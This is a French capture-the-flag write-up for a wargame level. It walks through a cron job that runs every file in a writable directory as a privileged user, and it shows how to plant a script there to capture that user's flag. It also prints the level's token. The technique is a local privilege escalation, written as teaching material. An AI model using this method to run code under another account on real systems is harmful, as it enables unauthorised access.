# Fichiers et Permissions

Aucun fichier d'interet dans le home

Cependant, a la connexion, on voit: "You have a new mail."

```bash
$> cat /var/mail/level05
*/2 * * * * su -c "sh /usr/sbin/openarenaserver" - flag05
$> ls -l /usr/sbin/openarenaserver
-rwxr-x---+ 1 flag05 flag05 94 Mar  5  2016 openarenaserver
```

1. */2 * * * *                  --> ressemble a une syntax cron <=> Toutes les 2 minutes
2. su -c "" - flag05            --> lance un subshell (su -c) en tant que flag05 en utilisant l'environnement de flag05, et execute la commande entre guillemets
3. sh /usr/sbin/openarenaserver --> lance openarenaserver avec sh

Le + a la fin de la ligne de permission indique que les droits ACL(Access Control List) sont actives.
Les droits ACL permettent un controle plus fin des permissions

```bash
$> getfacl /usr/sbin/openarenaserver
# file: usr/sbin/openarenaserver
# owner: flag05
# group: flag05
user::rwx           # flag05 peut lire ecrire executer
user:level05:r--    # level05 ne peut que lire
group::r-x
mask::r-x           # Indique les permissions max hors proprietaire du fichier
other::---
```

En resume:
    - flag05 a tout les droits
    - le groupe flag05 peut lire et executer
    - level05 peut lire
    - tout le reste ne peut rien faire


# Analyse du fichier

```bash
$> cat /usr/sbin/openarenaserver
#!/bin/sh

for i in /opt/openarenaserver/* ; do
	(ulimit -t 5; bash -x "$i")
	rm -f "$i"
done
```

Explications:
    - ulimit -t 5   --> Limite le temps processeur du processus a 5 secondes
    - bash -x "$i"  --> execute le fichier i avec bash

Ce script sh va executer tous les fichier du repertoire /opt/openarenaserver puis les supprimer


# Solution

On sait qu'openarenaserver execute les fichiers dans /opt/openarenaserver.
On sait qu'openarenaserver est lance toutes les deux minutes avec les droits de flag05.
On peut donc creer un script qui lance getflag, le placer dans /opt/openarenaserver et patienter 2 minutes.


```bash
$> chmod 777 .
$> echo "getflag" > script.sh
$> chmod 777 script.sh
$> ./script.sh
Check flag.Here is your token : 
Nope there is no token here for you sorry. Try again :)
$> cp script.sh /opt/openarenaserver
```

On patiente 2 minutes et ... rien. script.sh a bien disparu de /opt/openarenaserver mais rien ne s'affiche sur le terminal.
En fait cron, qui lance openarenaserver, tourne en arriere plan et n'est donc lien a aucun tty donc rien ne s'affiche.
Il faut rediriger la sortie de getflag dans un fichier.

```bash
$> echo "getflag > /tmp/flag" > script.sh
$> ./script.sh
$> cat /tmp/flag
Check flag.Here is your token : 
Nope there is no token here for you sorry. Try again :)
$> cp script.sh /opt/openarenaserver
# On patiente
$> cat /tmp/flag
Check flag.Here is your token : viuaaale9huek52boumoomioc
```


# Websites
https://www.linuxtricks.fr/wiki/cron-et-crontab-le-planificateur-de-taches
https://fr.wikipedia.org/wiki/Access_Control_List
https://linux.goffinet.org/administration/securite-locale/access-control-lists-acls-linux/